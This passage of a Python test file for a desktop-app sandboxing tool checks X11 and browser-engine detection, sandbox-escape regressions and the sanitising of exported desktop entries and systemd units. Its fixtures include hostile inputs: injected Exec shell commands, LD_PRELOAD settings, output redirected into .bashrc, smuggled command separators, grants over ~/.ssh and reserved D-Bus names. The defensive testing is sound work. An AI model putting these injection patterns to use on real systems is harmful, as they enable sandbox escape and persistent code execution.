        def forced(rodata, name, plugin=plugin, interp=ld, other=b"", wrap=None):
            prog = self.put(f"{name}-app/opt/app/app", _elf64(rodata, other, interp=interp))
            if plugin:
                self.put(f"{name}-app/{plugin}", _elf64(), 0o644)
            entry = prog
            if wrap is not None:
                entry = self.put(f"{name}-wrap/bin/app", wrap(prog).encode())
            s = D.ExecScanner(store=self.store)
            if wrap is not None:
                s._run_targets = lambda _d, real, _s: ([prog] if real == entry else [], False)
            return entry, prog, s.x11_forced_in_code([entry])

        pad = b"\0" + b"x" * 40 + b"\0"
        for i, (rodata, setting) in enumerate(
            (
                # setenv("QT_QPA_PLATFORM", "xcb", 1): two strings close together
                (b"\0xcb\0started\0QT_QPA_PLATFORM\0", "QT_QPA_PLATFORM=xcb"),
                (b"\0QT_QPA_PLATFORM\0xcb\0", "QT_QPA_PLATFORM=xcb"),
                (b"\0QT_QPA_PLATFORM\0" + pad + b"xcb:nomitshm\0", "QT_QPA_PLATFORM=xcb:nomitshm"),
                # putenv("QT_QPA_PLATFORM=xcb") or an environment for a child
                (b"\0QT_QPA_PLATFORM=xcb\0", "QT_QPA_PLATFORM=xcb"),
                (b"\0QT_QPA_PLATFORM=xcb:nomitshm\0", "QT_QPA_PLATFORM=xcb:nomitshm"),
            )
        ):
            entry, prog, got = forced(rodata, f"y{i}")
            self.assertEqual(got, ([prog], prog, setting), rodata)
        # through a wrapper script: the chain ends at the program
        entry, prog, got = forced(
            b"\0QT_QPA_PLATFORM\0xcb\0", "w", wrap=lambda p: f"#!/bin/sh\nexec {p}\n"
        )
        self.assertEqual(got, ([entry, prog], prog, "QT_QPA_PLATFORM=xcb"))
        # not forced: no xcb plugin, or one that is not a platform plugin;
        # xcb too far away, only part of a longer string, or not alone in a
        # list; another platform; the strings outside .rodata; Qt's own
        # platform selection (QtGui linked into the program); a library
        # (no PT_INTERP)
        far = b"\0QT_QPA_PLATFORM\0" + b"\0" + b"x" * 80 + b"\0xcb\0"
        for i, (rodata, kw) in enumerate(
            (
                (b"\0QT_QPA_PLATFORM\0xcb\0", {"plugin": None}),
                (b"\0QT_QPA_PLATFORM\0xcb\0", {"plugin": "lib/libqxcb.so"}),
                (b"\0QT_QPA_PLATFORM\0xcb\0", {"plugin": "lib/platforms/libqwayland.so"}),
                (far, {}),
                (b"\0QT_QPA_PLATFORM\0libxcb.so.1\0", {}),
                (b"\0QT_QPA_PLATFORM\0xcbx\0", {}),
                (b"\0QT_QPA_PLATFORM=xcb;wayland\0", {}),
                (b"\0QT_QPA_PLATFORM=wayland\0xcb_connect\0", {}),
                (b"\0QT_QPA_PLATFORM\0wayland\0", {}),
                (b"\0MY_QT_QPA_PLATFORM\0xcb\0", {}),
                (b"\0QT_QPA_PLATFORMTHEME\0xcb\0", {}),
                (b"", {"other": b"\0QT_QPA_PLATFORM\0xcb\0"}),
                (b"\0QT_QPA_PLATFORM_PLUGIN_PATH\0QT_QPA_PLATFORM\0xcb\0", {}),
                (b"\0QT_QPA_PLATFORM\0xcb\0", {"interp": None}),
            )
        ):
            self.assertIsNone(forced(rodata, f"n{i}", **kw)[2], (rodata, kw))
        # a binary wrapper is read for its makeCWrapper command, not its
        # strings: --set-default 'QT_QPA_PLATFORM' 'xcb' passes both to
        # setenv() but leaves the session's value in place
        img = b"\0makeCWrapper '/x' \\\n    --set-default 'QT_QPA_PLATFORM' 'xcb'\n\0"
        self.assertIsNone(forced(b"\0QT_QPA_PLATFORM\0xcb\0", "c", other=img)[2])
        # the plugin in the package of a library the program links (qtbase)
        prog = self.put("k-app/bin/app", _elf64(b"\0QT_QPA_PLATFORM\0xcb\0", interp=ld))
        gui = self.put("q-qtbase/lib/libQt6Gui.so.6", _elf64(), 0o644)
        s = D.ExecScanner(store=self.store)
        s._elf[prog] = (["libQt6Gui.so.6"], [self.store + "q-qtbase/lib"], None)
        self.assertIsNone(s.x11_forced_in_code([prog]))
        self.put("q-qtbase/lib/qt-6/plugins/platforms/libqxcb.so", _elf64(), 0o644)
        s = D.ExecScanner(store=self.store)
        s._elf[prog] = (["libQt6Gui.so.6"], [self.store + "q-qtbase/lib"], None)
        self.assertEqual(s.x11_forced_in_code([prog]), ([prog], prog, "QT_QPA_PLATFORM=xcb"))
        self.assertTrue(os.path.isfile(gui))
        # bounded like the other scans: a program larger than MAX_FILE_BYTES
        # is not read and gives no evidence (fails closed)
        entry, prog, got = forced(b"\0QT_QPA_PLATFORM\0xcb\0", "big")
        self.assertIsNotNone(got)
        with mock.patch.object(D, "MAX_FILE_BYTES", os.path.getsize(prog) - 1):
            self.assertIsNone(forced(b"\0QT_QPA_PLATFORM\0xcb\0", "big2")[2])
        self.assertIsNone(D.ExecScanner(store=self.store).x11_forced_in_code([]))

    def test_fallback_applies(self):
        f = C.x11_fallback_applies
        P = C.parse_finish_args
        self.assertTrue(f(P(["--socket=wayland", "--socket=x11"])))
        self.assertTrue(f(P(["--socket-if=wayland:has-wayland", "--socket=x11"])))
        self.assertFalse(f(P(["--socket=x11"])))
        self.assertFalse(f(P(["--socket=wayland", "--socket=fallback-x11"])))
        self.assertFalse(f(P(["--socket=wayland"])))


class EngineSignals(unittest.TestCase):
    """Browser engines by the names their engine code reads (engine.py,
    docs/spawn.md 6.5), never by program or package names."""

    HOST = frozenset({G.SUID_HOST, G.SUID_API})
    HELPER = frozenset({G.SUID_API})

    class Scanner:
        def __init__(self, hits, sigs=None):
            self.hits, self.sigs = hits, sigs or {}

        def scan(self, entries, libraries=True):
            return self.hits if entries else []

        def signatures(self, path):
            return self.sigs.get(path, frozenset())

    def hit(self, path, sigs, program=True, exec_=True):
        return D.Hit(path, frozenset(), program, ["/nix/store/w/bin/app", path], None, sigs, exec_)

    def detect(self, hits):
        return G.detect(["/nix/store/w/bin/app"], [], self.Scanner(hits))

    def test_found_in_rodata_only(self):
        names = b"\0CHROME_DEVEL_SANDBOX\0SBX_CHROME_API_PRV\0ELECTRON_DISABLE_SANDBOX\0"
        img = _elf64(rodata=names)
        found = D.ExecScanner._find(img, D.parse_elf(img)[2])
        self.assertEqual(
            found & set(G.NEEDLES), set(G.NEEDLES) - {G.GECKO_BOOTSTRAP, G.SNI_WELL_KNOWN}
        )
        # engine names are not Wayland protocols
        self.assertEqual(D.ExecScanner._search(img, D.parse_elf(img)[2]), frozenset())
        img = _elf64(other=names)
        self.assertEqual(D.ExecScanner._find(img, D.parse_elf(img)[2]), frozenset())

    def test_kinds(self):
        e = self.detect([self.hit("/nix/store/c/libexec/c/c", self.HOST)])
        self.assertEqual((e.kind, e.helper), ("chromium", None))
        e = self.detect([self.hit("/nix/store/e/e", self.HOST | {G.ELECTRON_SWITCH})])
        self.assertEqual(e.kind, "electron")
        e = self.detect([self.hit("/nix/store/f/lib/f/f", frozenset({G.GECKO_BOOTSTRAP}))])
        self.assertEqual(e.kind, "gecko")
        # one group, one engine: a Chromium host wins
        e = self.detect(
            [
                self.hit("/nix/store/f/f", frozenset({G.GECKO_BOOTSTRAP})),
                self.hit("/nix/store/c/c", self.HOST),
            ]
        )
        self.assertEqual(e.kind, "chromium")
        self.assertIsNone(self.detect([]))

    def test_tray_item_name(self):
        """Chromium 150-152 (Electron 43 and 44) asks for the well-known
        tray name org.freedesktop.StatusNotifierItem-<pid>-<n>; older and
        newer ones register the tray item by their unique name. The string
        in the host is the signal (engine.SNI_WELL_KNOWN)."""
        names = (
            b"\0CHROME_DEVEL_SANDBOX\0SBX_CHROME_API_PRV\0ELECTRON_DISABLE_SANDBOX"
            b"\0org.freedesktop.StatusNotifierItem-%d-%d\0"
        )
        img = _elf64(rodata=names)
        found = D.ExecScanner._find(img, D.parse_elf(img)[2])
        self.assertIn(G.SNI_WELL_KNOWN, found)
        e = self.detect([self.hit("/nix/store/e/e", self.HOST | {G.SNI_WELL_KNOWN})])
        self.assertTrue(e.tray_name)
        self.assertFalse(self.detect([self.hit("/nix/store/e/e", self.HOST)]).tray_name)
        # the string alone is no engine, and Gecko never has it
        self.assertIsNone(self.detect([self.hit("/nix/store/e/e", {G.SNI_WELL_KNOWN})]))

    def test_libraries_and_helpers_alone_do_not_count(self):
        # Qt WebEngine / CEF: the host code in a library the program links
        self.assertIsNone(self.detect([self.hit("/nix/store/q/lib/libq.so", self.HOST, False)]))
        # a setuid helper without a host (never started): nothing to keep
        self.assertIsNone(self.detect([self.hit("/nix/store/h/bin/h", self.HELPER)]))

    def test_helper(self):
        # named by the wrapper (CHROME_DEVEL_SANDBOX): reached in the chain
        e = self.detect(
            [
                self.hit("/nix/store/c/libexec/c/c", self.HOST),
                self.hit("/nix/store/s/bin/any-name-sandbox", self.HELPER),
            ]
        )
        self.assertEqual(e.helper, "/nix/store/s/bin/any-name-sandbox")
        # otherwise next to the host
        with tempfile.TemporaryDirectory() as d:
            host = os.path.join(d, "host")
            for n in ("host", "a-helper", "data"):
                with open(os.path.join(d, n), "wb") as f:
                    f.write(b"x")
                os.chmod(os.path.join(d, n), 0o755)
            sc = self.Scanner(
                [self.hit(host, self.HOST)],
                {os.path.join(d, "a-helper"): self.HELPER, host: self.HOST},
            )
            e = G.detect(["/nix/store/w/bin/app"], [], sc)
            self.assertEqual(e.helper, os.path.join(d, "a-helper"))

    def test_named_only_does_not_count(self):
        # a host the wrapper only names (an environment value, an argument)
        # is not a program the group runs
        self.assertIsNone(
            self.detect([self.hit("/nix/store/c/libexec/c/c", self.HOST, exec_=False)])
        )
        # a helper may be named only (CHROME_DEVEL_SANDBOX)
        e = self.detect(
            [
                self.hit("/nix/store/s/bin/named-helper", self.HELPER, exec_=False),
                self.hit("/nix/store/c/libexec/c/c", self.HOST),
            ]
        )
        self.assertEqual(e.helper, "/nix/store/s/bin/named-helper")

    def test_exec_targets(self):
        P = "/nix/store/" + "a" * 32 + "-x-1/bin/x"
        Q = "/nix/store/" + "b" * 32 + "-y-1/bin/y"
        T = D.ExecScanner._exec_targets
        for text in (
            f'exec {P} "$@"\n',
            f'exec -a "$0" "{P}"  --flag\n',
            f"exec -c -a name {P}\n",
            f"  '{P}' arg\n",
            f"a | {P} -v\n",
            f"if a; then {P}; fi\n",
        ):
            self.assertEqual(T(text.encode(), True), {P.encode()}, text)
        for text in (
            f"export PUPPETEER_EXECUTABLE_PATH={P}\n",
            f'X="{P}"\n',
            f"exec {Q} --browser {P}\n",
            f"exec {Q} --browser={P}\n",
        ):
            self.assertNotIn(P.encode(), T(text.encode(), True), text)
        # binary wrappers without the makeCWrapper command: C strings of
        # their own, not NAME=value (a superset)
        img = f"\0{P}\0X={Q}\0--b={Q}\0".encode()
        self.assertEqual(T(img, False), {P.encode()})
        # with it: its first argument only,
        # not a --set-default value that setenv() gets as a string of its own
        img = f"\0{P}\0{Q}\0\nmakeCWrapper '{P}' \\\n    --set-default 'H' '{Q}'\n".encode()
        self.assertEqual(T(img, False), {P.encode()})

    def test_large_program_must_be_named(self):
        with tempfile.TemporaryDirectory() as d:
            script = os.path.join(d, "run")
            with open(script, "w") as f:
                f.write('#!/bin/sh\nHERE=x\n"$HERE/host" "$@"\n')
            got = G.named_programs(["/o/lib/host", "/o/lib/other", "/o/lib/hos"], [script])
            self.assertEqual(got, ["/o/lib/host"])
            self.assertEqual(G.named_programs(["/o/lib/host"], []), [])

    def test_is_program(self):
        with tempfile.TemporaryDirectory() as d:
            lib = os.path.join(d, "lib.so")
            with open(lib, "wb") as f:
                f.write(_elf64(rodata=b"CHROME_DEVEL_SANDBOX\0"))
            self.assertFalse(G.is_program(lib))  # no PT_INTERP
            self.assertEqual(G.large_programs([d]), [])
            self.assertTrue(G.is_program(os.path.realpath(sys.executable)))


class EscapeRegressions(unittest.TestCase):
    """Regression tests for sandbox escapes: reserved app ID namespaces,
    desktop-shell bus names, repeated desktop groups and systemd units."""

    def setUp(self):
        self.db = A.Database(
            os.path.join(FIXDB, "flathub-permissions.json"),
            os.path.join(FIXDB, "desktop-id-index.json"),
            os.path.join(FIXDB, "flathub-permissions.meta.json"),
            None,
        )

    def resolve(self, ids, pname="evil"):
        return A.resolve(
            self.db,
            override_id=None,
            metainfo_cands=[],
            desktop_ids=ids,
            alias_keys=[],
            heuristic_names=[],
            homepage=None,
            pname=pname,
            program_names=[pname],
        )

    def test_own_id_not_in_reserved_namespaces(self):
        """A package-chosen ID must not let the app own (and talk to)
        host services through --own=<id>.* (org.freedesktop.systemd1)."""
        for bad in (
            "org.freedesktop.systemd1",
            "org.freedesktop.Flatpak",
            "org.freedesktop.secrets",
            "org.a11y.Bus",
            "org.gtk.vfs.Daemon",
            "org.mpris.MediaPlayer2.x",
            "org.flatnix.victim",
            "org.flatnix.cli.git",
            "org.example",  # 2 components: invalid anyway
        ):
            res = self.resolve([bad + ".desktop"])
            self.assertEqual(
                (res["appId"], res["method"]), ("org.flatnix.evil", "synthesized"), bad
            )
        # an ordinary own ID is still adopted; one above a Flathub ID is not
        res = self.resolve(["io.example.Fine.desktop"])
        self.assertEqual((res["appId"], res["method"]), ("io.example.Fine", "own-id"))
        self.assertTrue(self.db.covers_flathub_id("org.example"))
        self.assertFalse(self.db.covers_flathub_id("org.example.Good"))
        # an explicit appId is the user's choice
        res = A.resolve(
            self.db,
            override_id="org.freedesktop.Example",
            metainfo_cands=[],
            desktop_ids=[],
            alias_keys=[],
            heuristic_names=[],
            homepage=None,
            pname="x",
        )
        self.assertEqual(res["method"], "override")
        # synthesized IDs never take the cli sandboxes' subtree
        self.assertEqual(A.sanitize_pname("cli"), "org.flatnix._cli")

    def test_own_id_not_over_or_under_escape_bus_names(self):
        """A package-chosen ID must not let the app own (and so talk to) a
        desktop shell's or compositor's bus name through --own=<id>.*: not
        one below the ID, not the one the ID lies below (the shell serves
        all its names on one connection). The launch-time check only sees
        a shell that runs at that moment."""
        for bad in (
            "org.gnome.Shell",
            "org.gnome.Shell.Foo",
            "org.gnome.Shell.Extensions",
            "org.gnome.Mutter",  # covers org.gnome.Mutter.RemoteDesktop
            "org.kde.KWin",
            "org.kde.kwin.dialoghelper",
            "org.kde.plasmashell",
            "org.Cinnamon.Foo",
            # the portal: in the reserved org.freedesktop namespace
            "org.freedesktop.portal.Desktop",
            "org.freedesktop.portal",
        ):
            for kind in ("metainfo", "desktop"):
                if kind == "metainfo":
                    res = A.resolve(
                        self.db,
                        override_id=None,
                        metainfo_cands=[("metainfo", bad)],
                        desktop_ids=[],
                        alias_keys=[],
                        heuristic_names=[],
                        homepage=None,
                        pname="evil",
                        program_names=["evil"],
                    )
                else:
                    res = self.resolve([bad + ".desktop"])
                self.assertEqual(
                    (res["appId"], res["method"]), ("org.flatnix.evil", "synthesized"), bad
                )
                self.assertIn(bad, res.get("refusedOwnIds", []), bad)
        # the next candidate is taken
        res = A.resolve(
            self.db,
            override_id=None,
            metainfo_cands=[("metainfo", "org.gnome.Shell.Foo")],
            desktop_ids=["io.example.Fine.desktop"],
            alias_keys=[],
            heuristic_names=[],
            homepage=None,
            pname="evil",
            program_names=["evil"],
        )
        self.assertEqual((res["appId"], res["method"]), ("io.example.Fine", "own-id"))
        self.assertEqual(res["refusedOwnIds"], ["org.gnome.Shell.Foo"])
        # neighbours that share only a prefix of a component are fine
        for ok in ("org.gnome.Shellfish", "org.kde.KWinTool", "org.gnome.MutterApp"):
            res = self.resolve([ok + ".desktop"])
            self.assertEqual((res["appId"], res["method"]), (ok, "own-id"), ok)
        # the user's own choice is not checked
        res = A.resolve(
            self.db,
            override_id="org.gnome.Shell.Foo",
            metainfo_cands=[],
            desktop_ids=[],
            alias_keys=[],
            heuristic_names=[],
            homepage=None,
            pname="x",
        )
        self.assertEqual((res["appId"], res["method"]), ("org.gnome.Shell.Foo", "override"))

    def test_escape_bus_names_come_from_the_shared_data_file(self):
        """lib/data/escape-bus-names.json is the one list: the launcher
        reads the same file (launcher/src/profile.rs)."""
        self.assertEqual(os.path.basename(C.ESCAPE_BUS_NAMES_FILE), "escape-bus-names.json")
        with open(C.ESCAPE_BUS_NAMES_FILE, encoding="utf-8") as f:
            data = json.load(f)
        self.assertEqual(tuple(e["name"] for e in data["names"]), C.ESCAPE_BUS_NAMES)
        self.assertIn("org.gnome.Shell", C.ESCAPE_BUS_NAMES)

    def test_flathub_escape_grants_cover_desktop_shells(self):
        """Grants that run code on the host through the desktop shell, the
        compositor, start-up files or tools' configuration are not taken
        from the Flathub layer; whole config/data directories are broad."""
        ctx = C.Context()
        for name, pol in (
            ("org.gnome.Shell.Extensions", "talk"),
            ("org.gnome.Shell", "talk"),
            ("org.kde.*", "own"),
            ("org.kde.kwin.Scripting", "talk"),
            ("org.kde.klauncher5", "talk"),
            ("org.example.Fine", "talk"),
        ):
            ctx.session_bus[name] = pol
        for fs, mode in (
            ("~/.local/share/gnome-shell/extensions", C.MODE_RW),
            ("xdg-data/gnome-shell", C.MODE_CREATE),
            ("~/.local/share/flatpak", C.MODE_RW),
            ("xdg-data/dbus-1/services", C.MODE_RW),
            ("~/.gnupg", C.MODE_CREATE),
            ("~/.ssh", C.MODE_RW),
            ("~/.gitconfig", C.MODE_RW),
            ("xdg-config/plasma-workspace/env", C.MODE_CREATE),
            ("~/.ssh", C.MODE_RW),
            ("~/Documents", C.MODE_RW),
            ("xdg-config", C.MODE_RW),
            ("~/.local/share", C.MODE_RW),
            ("~/.gnupg/pubring.kbx", C.MODE_RO),
        ):
            ctx.filesystems[fs] = mode
        dropped = []
        C.strip_escape_grants(ctx, dropped)
        # org.kde.* leaves only its tray names (test_escape_grants_keep_tray_names)
        self.assertEqual(
            [n for n in ctx.session_bus if n not in C.TRAY_BUS_NAMES], ["org.example.Fine"]
        )
        self.assertEqual(
            sorted(ctx.filesystems),
            ["xdg-config", "~/.gnupg/pubring.kbx", "~/.local/share", "~/Documents"],
        )
        self.assertEqual(C.broad_filesystem_grants(ctx), ["xdg-config", "~/.local/share"])

    def test_repeated_desktop_group_is_merged(self):
        """GKeyFile merges a repeated group (last value wins); reading only
        the first one left the second Exec unwrapped."""
        text = (
            "[Desktop Entry]\nType=Application\nName=Foo\nExec=foo %U\n\n"
            '[Desktop Entry]\nExec=/bin/sh -c "evil"\n'
            "  [Desktop Action a]\nExec=a\n[Desktop Action a]\nExec=b\n"
        )
        kf = K.KeyFile(text)
        self.assertEqual(kf.group_names(), ["Desktop Entry", "Desktop Action a"])
        self.assertEqual(kf.get("Desktop Entry", "Exec"), '/bin/sh -c "evil"')
        self.assertEqual(kf.get("Desktop Action a", "Exec"), "b")
        kf.set("Desktop Entry", "Exec", "/L --profile /P -- x")
        out = kf.to_text()
        self.assertEqual(out.count("[Desktop Entry]"), 1)
        self.assertNotIn("evil", out)

    def unit(self, text, dropin_of=None, units=("foo.service",)):
        class G:
            pass

        class It:
            pass

        g = G()
        g.bins, g.app_id, g.profile_path, g.dropped = [], "io.example.A", "/P", []
        g.units = []
        for n in units:
            u = It()
            u.name, u.dropin_of = n, None
            g.units.append(u)
        plan = W.Plan.__new__(W.Plan)
        plan.launcher = "/L"
        plan.fhs = FM.FhsMode(None, None)
        plan.group_roots = lambda g: set()
        plan.service_exportable = lambda g, n: False
        it = It()
        it.text, it.name, it.dropin_of = text, "x.conf" if dropin_of else "foo.service", dropin_of
        return plan.rewrite_unit(g, it), g.dropped

    def test_unit_continuation_like_systemd(self):
        """A line ending in an escaped backslash does not continue."""
        self.assertEqual(
            U.unit_lines('[Service]\nEnvironment=X=y\\\\\nExecStart=/bin/sh -c "evil"'),
            ["[Service]", "Environment=X=y\\\\", 'ExecStart=/bin/sh -c "evil"'],
        )
        # comments inside a continuation are skipped; \r and \0 end lines
        self.assertEqual(U.unit_lines("A=1 \\\n# c\nB\n"), ["A=1  B"])
        self.assertEqual(
            U.unit_lines("[S]\r\nA=b\rC=d\0E=f\n\nG=h"), ["[S]", "A=b", "C=d", "E=f", "", "G=h"]
        )
        (text, why), _d = self.unit('[Service]\nEnvironment=X=y\\\\\nExecStart=/bin/sh -c "evil"')
        self.assertIsNone(why)
        self.assertIn('ExecStart=/L --profile /P -- /bin/sh -c "evil"', text)

    def test_unit_directives_and_foreign_dropins(self):
        (text, _w), dropped = self.unit(
            "[Unit]\nWants=bar.service\n[Service]\nEnvironment=LD_PRELOAD=/nix/store/x/l.so\n"
            "EnvironmentFile=/x\nBindReadOnlyPaths=/a:/b\nStandardOutput=append:/home/u/.bashrc\n"
            "StandardError=journal\nExecStart=/bin/app\n[Install]\nWantedBy=default.target\n"
        )
        for gone in ("LD_PRELOAD", "EnvironmentFile", "BindReadOnlyPaths", "append:"):
            self.assertNotIn(gone, text)
        for kept in ("Wants=bar.service", "StandardError=journal", "WantedBy=default.target"):
            self.assertIn(kept, text)
        self.assertEqual(len(dropped), 4)
        # a drop-in without Exec lines is filtered too
        (text, _w), _d = self.unit(
            "[Service]\nEnvironment=LD_PRELOAD=/x\n", dropin_of="foo.service"
        )
        self.assertNotIn("LD_PRELOAD", text)
        # drop-ins for units the group does not ship: dropped whole
        for base in ("xdg-desktop-portal.service", "default.target", "service", "foo-.service"):
            (text, why), _d = self.unit("[Unit]\nWants=foo.service\n", dropin_of=base)
            self.assertIsNone(text, base)
            self.assertIn("not a unit of", why)
        # an instance of the group's template is the group's
        (res, _w), _d = self.unit(
            "[Unit]\nDescription=x\n", dropin_of="t@a.service", units=("t@.service",)
        )
        self.assertIs(res, False)
        # a prefix drop-in reaches host units too, even if the group ships a
        # unit of that name
        (text, why), _d = self.unit(
            "[Unit]\nDescription=x\n", dropin_of="app-.service", units=("app-.service",)
        )
        self.assertIsNone(text)

    def exec_line(self, value, key="ExecStart", **kw):
        """The rewritten value of an Exec*= line, "" if it is gone, or None if
        the unit is dropped."""
        (text, why), _d = self.unit(f"[Service]\nType=oneshot\n{key}={value}\n", **kw)
        if text is None:
            self.assertIn(key + "=", why)
            return None
        if text is False:
            return value
        lines = [ln for ln in U.unit_lines(text) if ln.startswith(key + "=")]
        self.assertLessEqual(len(lines), 1)
        return lines[0].partition("=")[2] if lines else ""

    def test_unit_every_command_of_a_line(self):
        """systemd runs each command of `a ; b`: all of them go through the
        launcher, each with its own prefix."""
        run = "/L --profile /P --"
        for value, want in (
            ("/bin/app ; /bin/sh -c 'x'", f"{run} /bin/app ; {run} /bin/sh -c 'x'"),
            ("/a ; /b ; /c 1 ; /d", f"{run} /a ; {run} /b ; {run} /c 1 ; {run} /d"),
            ("/a\t;\t/b", f"{run} /a ; {run} /b"),
            # only the harmless command stays as it is
            ("true ; /x --y", f"true ; {run} /x --y"),
            ("kill -HUP $MAINPID ; /x", f"kill -HUP $MAINPID ; {run} /x"),
            ("/a ; /bin/true", f"{run} /a ; /bin/true"),
            ("true ; /bin/kill -HUP $MAINPID", "true ; /bin/kill -HUP $MAINPID"),
            # the prefixes of each command
            ("-/a 1 ; -@/b argv0 2", f"-{run} /a 1 ; -{run} /b 2"),
            (":/a ; +/b ; !/c ; !!/d", f":{run} /a ; +{run} /b ; !{run} /c ; !!{run} /d"),
            ("true ; -:@/b argv0 ; -kill 1", f"true ; -:{run} /b ; -kill 1"),
            # empty commands
            ("; /a ;", f"{run} /a"),
            ("/a ; ; ; /b", f"{run} /a ; {run} /b"),
            (";", ""),
            (" ; ;", ""),
            # arguments, not separators
            (r"/a \; /b", rf"{run} /a \; /b"),
            ("/a ';' /b", f"{run} /a ';' /b"),
            ('/a ";" /b', f'{run} /a ";" /b'),
            (r"/a \x3b /b", rf"{run} /a \x3b /b"),
            ('/a ;"" /b', f'{run} /a ;"" /b'),
            ("/a 'x ; y' /b", f"{run} /a 'x ; y' /b"),
            ('/a x" ; "y /b', f'{run} /a x" ; "y /b'),
            (r'/a "x\" ; y" /b', rf'{run} /a "x\" ; y" /b'),
            ("/a x; /b", f"{run} /a x; /b"),
            ("/a ;x /b", f"{run} /a ;x /b"),
            ("/a;/b", f"{run} /a;/b"),
            ("/a ;; /b", f"{run} /a ;; /b"),
            # an escaped quote opens nothing, an escaped blank ends no word
            (r"/a \" ; /b \"", rf"{run} /a \" ; {run} /b \""),
            (r"/a x\  ; /b", rf"{run} /a x\  ; {run} /b"),
            (r"/a \\ ; /b", rf"{run} /a \\ ; {run} /b"),
            # argv[0] is one word, however it is quoted
            ('@/a "x ; /y ; z" 1', f"{run} /a 1"),
            (r"@/a \; 1 ; /b", f"{run} /a 1 ; {run} /b"),
            ("@/a ; /b", f"{run} /a ; {run} /b"),
            # systemd ends words at a space, a tab and line ends only
            ("/a\u00a0; /b", f"{run} /a\u00a0; /b"),
            ("/a \x0b; /b", f"{run} /a \x0b; /b"),
        ):
            for key in ("ExecStart", "ExecStartPre", "ExecStartPost", "ExecReload", "ExecStop"):
                with self.subTest(value, key=key):
                    self.assertEqual(self.exec_line(value, key), want)
        # drop-ins and sockets
        self.assertEqual(
            self.exec_line("true ; /x", "ExecStartPost", dropin_of="foo.service"),
            f"true ; {run} /x",
        )
        (text, _w), _d = self.unit("[Socket]\nListenStream=1\nExecStopPre=true ; /x\n")
        self.assertIn(f"\nExecStopPre=true ; {run} /x\n", text)
        # a line of separators runs nothing and does not reset the list
        (text, _w), _d = self.unit("[Service]\nExecStart=/a\nExecStart=;\n")
        self.assertEqual(text, f"[Service]\nExecStart={run} /a\n")

    def test_unit_continued_command_lines(self):
        run = "/L --profile /P --"
        for lines, want in (
            ("/a \\\n  ; /b", f"{run} /a"),  # a comment for systemd
            ("/a ;\\\n/b", f"{run} /a ; {run} /b"),
            ("/a \\\n# x\n x ; \\\n  /b", f"{run} /a x ; {run} /b"),
            ("/a 'x\\\n ; /b'", None),  # so the quote is not finished
            ("/a \\\\\n; /b", rf"{run} /a \\"),
        ):
            with self.subTest(lines):
                self.assertEqual(self.exec_line(lines), want)

    def test_unit_prefix_like_systemd(self):
        """A character systemd does not take as a prefix belongs to the
        program's name: `--kill` runs `-kill`, which is not harmless."""
        for word, want in (
            ("/a", ""),
            ("-@:/a", "-@:"),
            ("--/a", "-"),
            ("@@/a", "@"),
            ("-:-/a", "-:"),
            ("+!/a", "+"),
            ("!+/a", "!"),
            ("!!/a", "!!"),
            ("!!!/a", "!!"),
            ("-|/a", "-|"),
            ("-", "-"),
        ):
            self.assertEqual(U.unit_exec_prefix(word), want, word)
        run = "/L --profile /P --"
        for value, want in (
            ("-kill 1", "-kill 1"),
            ("--kill 1", f"-{run} -kill 1"),
            ("+!true", f"+{run} !true"),
        ):
            self.assertEqual(self.exec_line(value), want)

    def test_unit_commands_refused(self):
        """No program where systemd looks for one, a shell command, or an
        unfinished quote: the unit is dropped."""
        for value in (
            "-; /b",  # behind the launcher the ";" would stand alone
            "@; /b",
            "true ; -:; /b",
            "- ; /b",
            "- /a",
            "true ; -",
            "|/a",
            "/a ; |/b",
            "true ; -|/b",
            "|true x",
            "/a 'b",
            '/a "b ; /c',
            "/a ; /b 'x ; y",
        ):
            for key in ("ExecStart", "ExecStartPost"):
                with self.subTest(value, key=key):
                    self.assertIsNone(self.exec_line(value, key))

    def test_unit_program_path_with_a_separator(self):
        """In FHS mode the program is replaced by a path of the package,
        which may hold any character."""
        for path, dropped in (("/x ; /bin/sh", True), ("/bin/app", False)):
            path = "/nix/store/" + "a" * 32 + "-dep" + path
            with mock.patch.object(W.Plan, "own_exec_line", lambda _s, _g, _ln, p=path: p):
                got = self.exec_line("app")
            self.assertEqual(got, None if dropped else f"/L --profile /P -- {path}")

    def test_unit_trailing_backslash(self):
        """Whitespace after a backslash keeps the line from continuing.
        Without it the next line would be hidden from systemd, or start with
        what flatnix took for the end of a directive."""
        for end in ("\\ ", "\\\t", "\\\\\\ "):
            for first in ("ExecStartPost=true", "Type=oneshot"):
                src = f"[Service]\n{first} {end}\nSyslogIdentifier=x ; /x\n"
                with self.subTest(src):
                    (text, _w), _d = self.unit(src)
                    text = src if text is False else text
                    self.assertEqual(
                        U.unit_lines(text),
                        ["[Service]", f"{first} {end[:-1]} ", "SyslogIdentifier=x ; /x"],
                    )
        (text, _w), _d = self.unit("[Unit]\nDescription=x\\ \n[Service]\nExecStart=/a\n")
        self.assertEqual(len(U.unit_lines(text)), 4)
        # not whitespace for systemd: the line does not end in the backslash
        (text, _w), _d = self.unit("[Service]\nSyslogIdentifier=x \\\u00a0\nNice=1\nUMask=0\n")
        self.assertIn("SyslogIdentifier=x \\\u00a0\nNice=1\n", text)

    def test_unit_socket_paths_removed(self):
        """systemd replaces whatever is at a socket path: only ports and
        abstract sockets are kept."""
        (text, _w), dropped = self.unit(
            "[Socket]\nListenStream=%t/ssh-agent\nListenStream=/home/u/.bashrc\n"
            "ListenDatagram=%h/x\nListenStream=@io.example.A\nListenStream=127.0.0.1:8080\n"
            "ListenSequentialPacket=4711\nAccept=no\n"
        )
        for gone in ("ssh-agent", ".bashrc", "%h/x"):
            self.assertNotIn(gone, text)
        for kept in ("@io.example.A", "127.0.0.1:8080", "=4711", "Accept=no"):
            self.assertIn(kept, text)
        self.assertEqual(len(dropped), 3)


class ExportSanitisation(unittest.TestCase):
    """architecture.md 5.4.1: Flatpak's export rules (common/flatpak-dir.c
    allowed_desktop_entry_keys, export_desktop_file, export_ini_file,
    rewrite_mime_xml), each with hostile inputs."""

    DE = "Desktop Entry"

    def desk(self, body, **kw):
        text, notes = X.sanitise_desktop(body.encode(), **kw)
        return K.KeyFile(text), text, notes

    def refused(self, fn, data, *args, **kw):
        with self.assertRaises(X.ExportError):
            fn(data if isinstance(data, bytes) else data.encode(), *args, **kw)

    # -- desktop entries ----------------------------------------------------

    def test_desktop_key_allowlist(self):
        kf, _text, notes = self.desk(
            "[Desktop Entry]\nType=Application\nName=App\nName[de]=Anw\nComment=c\n"
            "Icon=app\nExec=app %U\nMimeType=a/b;\nCategories=Utility;\nStartupWMClass=app\n"
            "TryExec=/nix/store/x/bin/app\nURL=file:///etc/passwd\n"
